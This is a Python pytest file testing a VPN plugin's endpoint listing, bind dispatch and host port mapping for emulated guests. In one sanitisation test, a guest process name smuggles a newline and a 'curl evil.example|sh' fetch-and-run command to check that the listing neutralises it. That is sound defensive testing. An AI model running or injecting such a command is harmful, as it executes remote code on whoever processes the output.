"""Host-side tests for the VPN plugin (endpoints listing and bind dispatch).

The VPN plugin's __init__ launches host-side processes (vpn/vsock bridges), so
it isn't null-backend-loadable via penguin.testing.load_pyplugin. The helpers
under test here are pure or easily isolated, so we exercise them directly on an
instance built with __new__ (no __init__), setting only the attributes they
read. The in-guest path is covered by the tests/integration test_target
netbinds.yaml verifier conditions.
"""
import importlib.util
import logging
import select
import signal
import socket
import stat
import subprocess
import sys
import threading
import types
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]
VPN = REPO_ROOT / "pyplugins" / "actuation" / "vpn.py"


def _load_vpn_module(name):
    # vpn.py imports `jc` (not a test dependency) at module scope but the
    # endpoints helper never touches it; stub it so the import succeeds off-guest.
    sys.modules.setdefault("jc", types.ModuleType("jc"))
    spec = importlib.util.spec_from_file_location(name, str(VPN))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _vpn(mod, tmp_path, bridges):
    vpn = mod.VPN.__new__(mod.VPN)
    vpn.outdir = str(tmp_path)
    vpn.exposed_ip = "192.168.100.2"
    vpn.bridges_made = bridges
    return vpn


def test_endpoints_listing(tmp_path):
    mod = _load_vpn_module("vpn_plugin_endpoints")
    vpn = _vpn(mod, tmp_path, {
        ("tcp", "0.0.0.0", 23): {"procname": "telnetd", "ipvn": 4, "host_port": 2323},
        ("tcp", "[::]", 80): {"procname": "httpd", "ipvn": 6, "host_port": 8080},
        ("udp", "0.0.0.0", 53): {"procname": "dnsmasq", "ipvn": 4, "host_port": 53},
    })
    vpn._write_endpoints()

    endpoints = (tmp_path / "endpoints.txt").read_text()
    assert "tcp 192.168.100.2:2323 -> 0.0.0.0:23 (telnetd)\n" in endpoints
    assert "tcp 192.168.100.2:8080 -> [::]:80 (httpd)\n" in endpoints
    assert "udp 192.168.100.2:53 -> 0.0.0.0:53 (dnsmasq)\n" in endpoints


def test_endpoints_sanitizes_guest_procname(tmp_path):
    """A guest can set its comm to include newlines/control chars (prctl
    PR_SET_NAME); those must be neutralized in the generated listing."""
    mod = _load_vpn_module("vpn_plugin_endpoints_sanitize")
    evil = "x\ncurl evil.example|sh #"
    vpn = _vpn(mod, tmp_path, {
        ("tcp", "0.0.0.0", 8080): {"procname": evil, "ipvn": 4, "host_port": 8080},
    })
    vpn._write_endpoints()

    endpoints = (tmp_path / "endpoints.txt").read_text()
    # One line, newline neutralized to '?'.
    assert endpoints == "tcp 192.168.100.2:8080 -> 0.0.0.0:8080 (x?curl evil.example|sh #)\n"
    assert mod._sanitize_label("tab\there") == "tab?here"


# --- on_bind dispatch ------------------------------------------------------
#
# When a bind arrives on a not-yet-seen concrete IP, on_bind first re-bridges
# every previously-wildcarded service onto that IP, then bridges the bind that
# actually fired. The re-bridge loop must not clobber the real bind's own
# arguments: a Python loop target leaks into the enclosing function scope, so
# reusing a parameter name there silently rewrites the pending bind. Because
# wild_ips is a set, which entry lands last varies per process (string hash
# randomization), which made the resulting corruption non-deterministic.


def _bind_vpn(mod, wild_ips):
    """A VPN instance wired up for on_bind, with bridge/publish captured."""
    vpn = mod.VPN.__new__(mod.VPN)
    vpn.exposed_ip = "192.168.100.2"
    vpn.seen_ips = set()
    vpn.wild_ips = wild_ips
    vpn.active_listeners = set()

    vpn.bridged = []
    vpn.published = []

    def fake_bridge(sock_type, ip, guest_port, procname, ipvn):
        vpn.bridged.append((sock_type, ip, guest_port, procname))
        return 10000 + guest_port

    vpn.bridge = fake_bridge

    class _Plugins:
        def publish(self, _self, _event, proto, guest_ip, guest_port, host_port, host_ip, procname):
            vpn.published.append((proto, guest_ip, guest_port, procname))

    mod.plugins = _Plugins()
    return vpn


def test_on_bind_new_ip_keeps_its_own_protocol():
    """A TCP bind on a newly-seen IP must be bridged as TCP even though the
    wildcard re-bridge loop above it just handled a UDP service."""
    mod = _load_vpn_module("vpn_plugin_on_bind_proto")
    vpn = _bind_vpn(mod, {("udp", 4444, "netcat")})

    vpn.on_bind("tcp", 4, "192.168.0.1", 9999, "lighttpd")

    # Last bridge/publish belong to the bind that actually fired.
    assert vpn.bridged[-1] == ("tcp", "192.168.0.1", 9999, "lighttpd")
    assert vpn.published[-1] == ("tcp", "192.168.0.1", 9999, "lighttpd")


@pytest.mark.parametrize("order", [
    [("tcp", 8000, "httpd"), ("udp", 4444, "netcat")],
    [("udp", 4444, "netcat"), ("tcp", 8000, "httpd")],
])
def test_on_bind_new_ip_protocol_survives_any_wild_order(order):
    """Whatever order wild_ips iterates in, the pending bind's protocol stands.

    wild_ips is a set in production, so its order is not ours to choose; a list
    is substituted here to pin down both orderings deterministically.
    """
    mod = _load_vpn_module("vpn_plugin_on_bind_order")
    vpn = _bind_vpn(mod, order)

    vpn.on_bind("tcp", 4, "192.168.0.1", 9999, "lighttpd")

    assert vpn.bridged[-1] == ("tcp", "192.168.0.1", 9999, "lighttpd")
    assert vpn.published[-1] == ("tcp", "192.168.0.1", 9999, "lighttpd")


def test_on_bind_rebridged_wildcard_keeps_its_own_procname():
    """A wildcard service re-bridged onto a new IP is still owned by the
    process that bound the wildcard, not by whoever bound the new IP. The
    published event must agree with what bridge() recorded."""
    mod = _load_vpn_module("vpn_plugin_on_bind_procname")
    vpn = _bind_vpn(mod, {("tcp", 80, "httpd")})

    vpn.on_bind("tcp", 4, "192.168.0.1", 9999, "lighttpd")

    assert vpn.bridged[0] == ("tcp", "192.168.0.1", 80, "httpd")
    assert vpn.published[0] == ("tcp", "192.168.0.1", 80, "httpd")


# --- fixed port maps on the wildcard -----------------------------------------
#
# A fixed map's guest IP is recorded in seen_ips so wildcard services are also
# bridged onto it. A map on 0.0.0.0 must not land there: on_bind would then
# re-bridge a 0.0.0.0 bind onto 0.0.0.0, claim the same fixed host port twice,
# and the "not free" error would abort bridging of the concrete-IP copies.


class _Logger:
    def info(self, *_a, **_k):
        pass


def _fixed_map_vpn(mod, port_maps):
    vpn = _bind_vpn(mod, set())
    vpn.logger = _Logger()
    vpn.fixed_maps = {}
    vpn._load_fixed_maps(port_maps)

    claimed = set()

    def fixed_port_bridge(sock_type, ip, guest_port, procname, ipvn):
        # Mirror map_bound_socket: a fixed host port can be bound only once.
        host_port = vpn.fixed_maps.get((sock_type, ip, guest_port), 20000 + len(claimed))
        if host_port in claimed:
            raise RuntimeError(f"User requested to map host port {host_port} but it is not free")
        claimed.add(host_port)
        vpn.bridged.append((sock_type, ip, guest_port, procname))
        return host_port

    vpn.bridge = fixed_port_bridge
    return vpn


def test_fixed_map_wildcard_is_not_a_seen_ip():
    mod = _load_vpn_module("vpn_plugin_fixed_map_seen")
    vpn = _fixed_map_vpn(mod, "tcp:2022:0.0.0.0:22,tcp:3022:192.168.1.1:22")

    assert vpn.seen_ips == {"192.168.1.1"}
    assert vpn.fixed_maps == {("tcp", "0.0.0.0", 22): 2022, ("tcp", "192.168.1.1", 22): 3022}


def test_fixed_map_wildcard_bind_bridges_every_seen_ip():
    """A wildcard bind with a fixed map is bridged once on the wildcard and
    once per concrete IP, each on its own host port."""
    mod = _load_vpn_module("vpn_plugin_fixed_map_bind")
    vpn = _fixed_map_vpn(mod, "tcp:2022:0.0.0.0:22,tcp:3022:192.168.1.1:22")
    vpn.seen_ips.add("127.0.0.1")

    vpn.on_bind("tcp", 4, "0.0.0.0", 22, "dropbear")

    assert sorted(vpn.bridged) == sorted([
        ("tcp", "0.0.0.0", 22, "dropbear"),
        ("tcp", "192.168.1.1", 22, "dropbear"),
        ("tcp", "127.0.0.1", 22, "dropbear"),
    ])


# --- host port availability per protocol -------------------------------------
#
# TCP and UDP have separate port spaces on the host, so a TCP service and a
# UDP service may share a host port number. Two services of the same protocol
# may not. Both the plugin's own record of claimed ports and the host probe
# must be protocol-aware.


def _port_vpn(mod):
    vpn = mod.VPN.__new__(mod.VPN)
    vpn.mapped_ports = set()
    vpn.fixed_maps = {}
    vpn.has_perms = True
    return vpn


def _held_port(kind):
    """A socket of the given kind bound to an OS-chosen localhost port."""
    s = socket.socket(socket.AF_INET, kind)
    s.bind(("localhost", 0))
    return s, s.getsockname()[1]


@pytest.mark.parametrize("claimed, other", [("tcp", "udp"), ("udp", "tcp")])
def test_mapped_port_blocks_only_its_own_protocol(claimed, other):
    mod = _load_vpn_module(f"vpn_plugin_port_mapped_{claimed}")
    vpn = _port_vpn(mod)
    # Pick a host port free for both protocols, then record it as ours.
    s, port = _held_port(socket.SOCK_STREAM)
    s.close()
    vpn.mapped_ports.add((claimed, port))

    assert not vpn._is_port_available(port, claimed)
    assert vpn._is_port_available(port, other)


@pytest.mark.parametrize("held, other", [
    (socket.SOCK_STREAM, "udp"),
    (socket.SOCK_DGRAM, "tcp"),
])
def test_host_probe_uses_the_protocols_socket_type(held, other):
    """A port held on the host by one protocol is busy for that protocol only."""
    mod = _load_vpn_module("vpn_plugin_port_probe")
    vpn = _port_vpn(mod)
    same = "tcp" if held == socket.SOCK_STREAM else "udp"
    s, port = _held_port(held)
    try:
        assert not vpn._is_port_available(port, same)
        assert vpn._is_port_available(port, other)
    finally:
        s.close()


def test_udp_host_conflict_is_detected():
    """A UDP port in use on the host is not offered to a UDP bridge (the old
    TCP-only probe missed this) and the search moves past it."""
    mod = _load_vpn_module("vpn_plugin_port_udp_conflict")
    vpn = _port_vpn(mod)
    s, port = _held_port(socket.SOCK_DGRAM)
    try:
        assert not vpn._is_port_available(port, "udp")
        assert vpn._find_free_port(port, "udp") != port
    finally:
        s.close()


def _mapping_vpn(mod):
    vpn = _port_vpn(mod)
    vpn.fixed_maps = {}
    vpn.exposed_ip = "192.168.100.2"
    vpn.container_name = None
    vpn.logger = _Logger()
    return vpn


def test_tcp_and_udp_share_a_host_port():
    """Same guest port over TCP then UDP: both land on the same host port."""
    mod = _load_vpn_module("vpn_plugin_port_share")
    vpn = _mapping_vpn(mod)
    s, port = _held_port(socket.SOCK_STREAM)
    s.close()

    tcp_port = vpn.map_bound_socket("tcp", "0.0.0.0", port, "dnsmasq")
    vpn.mapped_ports.add(("tcp", tcp_port))
    udp_port = vpn.map_bound_socket("udp", "0.0.0.0", port, "dnsmasq")

    assert tcp_port == port
    assert udp_port == port


@pytest.mark.parametrize("proto", ["tcp", "udp"])
def test_same_protocol_does_not_share_a_host_port(proto):
    """A second bind of the same protocol on the same guest port (e.g. on
    another guest IP) is moved to a different host port."""
    mod = _load_vpn_module(f"vpn_plugin_port_same_{proto}")
    vpn = _mapping_vpn(mod)
    s, port = _held_port(socket.SOCK_STREAM)
    s.close()

    first = vpn.map_bound_socket(proto, "0.0.0.0", port, "svc")
    vpn.mapped_ports.add((proto, first))
    second = vpn.map_bound_socket(proto, "192.168.1.1", port, "svc")

    assert first == port
    assert second != first


def test_fixed_map_may_reuse_a_port_held_by_the_other_protocol():
    """A user fixed map for UDP on a host port already bridged for TCP is
    accepted; a second TCP fixed map on it is still refused."""
    mod = _load_vpn_module("vpn_plugin_port_fixed_share")
    vpn = _mapping_vpn(mod)
    s, port = _held_port(socket.SOCK_STREAM)
    s.close()
    vpn.fixed_maps = {
        ("udp", "0.0.0.0", 53): port,
        ("tcp", "192.168.1.1", 53): port,
    }
    vpn.mapped_ports.add(("tcp", port))

    assert vpn.map_bound_socket("udp", "0.0.0.0", 53, "dnsmasq") == port
    with pytest.raises(RuntimeError, match="not free"):
        vpn.map_bound_socket("tcp", "192.168.1.1", 53, "dnsmasq")


READER = """
import sys
with open(sys.argv[1]) as f:
    print("open", flush=True)
    for line in f:
        print(line, end="", flush=True)
print("end of file", flush=True)
"""


@pytest.fixture
def launched_vpn(tmp_path, monkeypatch):
    """A VPN whose host process is a stand-in that prints the events it reads."""
    mod = _load_vpn_module("vpn_plugin_event_pipe")
    popen, started = subprocess.Popen, []

    def fake_popen(cmd, **_):
        cmd = [str(c) for c in cmd]
        reader = "-e" in cmd
        cmd = [sys.executable, "-c", READER, cmd[cmd.index("-e") + 1]] if reader else ["sleep", "60"]
        started.append(popen(cmd, stdout=subprocess.PIPE, text=True))
        return started[-1]

    monkeypatch.setattr(mod.subprocess, "Popen", fake_popen)
    monkeypatch.setattr(mod, "running_vpns", [])
    vpn = _vpn(mod, tmp_path, {})
    vpn.logger = logging.getLogger("test-vpn-events")
    vpn.lock = threading.Lock()
    vpn.spoof, vpn.routes, vpn.default_interface = None, {}, None
    vpn.launch_host_vpn(3, str(tmp_path / "vsock"), str(tmp_path / "uds"))
    yield vpn
    for p in started:
        p.kill()
        p.wait()


def test_host_vpn_gets_every_bridge_and_never_an_end_of_file(launched_vpn):
    """At the end of a regular file the host VPN reads again in a tight loop,
    which used one host CPU for as long as the guest ran."""
    vpn = launched_vpn
    out = vpn.host_vpn.stdout
    vpn._do_bridge("tcp", "0.0.0.0", 80, "httpd", 4, 8080)
    assert out.readline() == "open\n"
    assert out.readline() == "tcp,0.0.0.0:80,0.0.0.0:8080,0.0.0.0:0,\n"
    assert select.select([out], [], [], 0.5)[0] == []  # waiting, not at the end
    vpn._do_bridge("udp", "0.0.0.0", 53, "dnsmasq", 4, 53)
    assert out.readline() == "udp,0.0.0.0:53,0.0.0.0:53,0.0.0.0:0,\n"
    assert vpn.host_vpn.poll() is None


def test_event_pipe_does_not_block_or_outlive_the_run(launched_vpn, caplog):
    vpn = launched_vpn
    path = Path(vpn.event_dir.name)
    assert stat.S_ISFIFO((path / "events").stat().st_mode)
    vpn.host_vpn.stdout.readline()
    vpn.host_vpn.send_signal(signal.SIGSTOP)
    for _ in range(3000):  # more than a pipe holds
        vpn._send_event("tcp,0.0.0.0:80,0.0.0.0:8080,0.0.0.0:0,\n")
    assert "Host VPN is not reading its events" in caplog.text
    vpn.host_vpn.kill()
    vpn.uninit()
    assert not path.exists()
    vpn._send_event("late bridge thread\n")  # must not raise
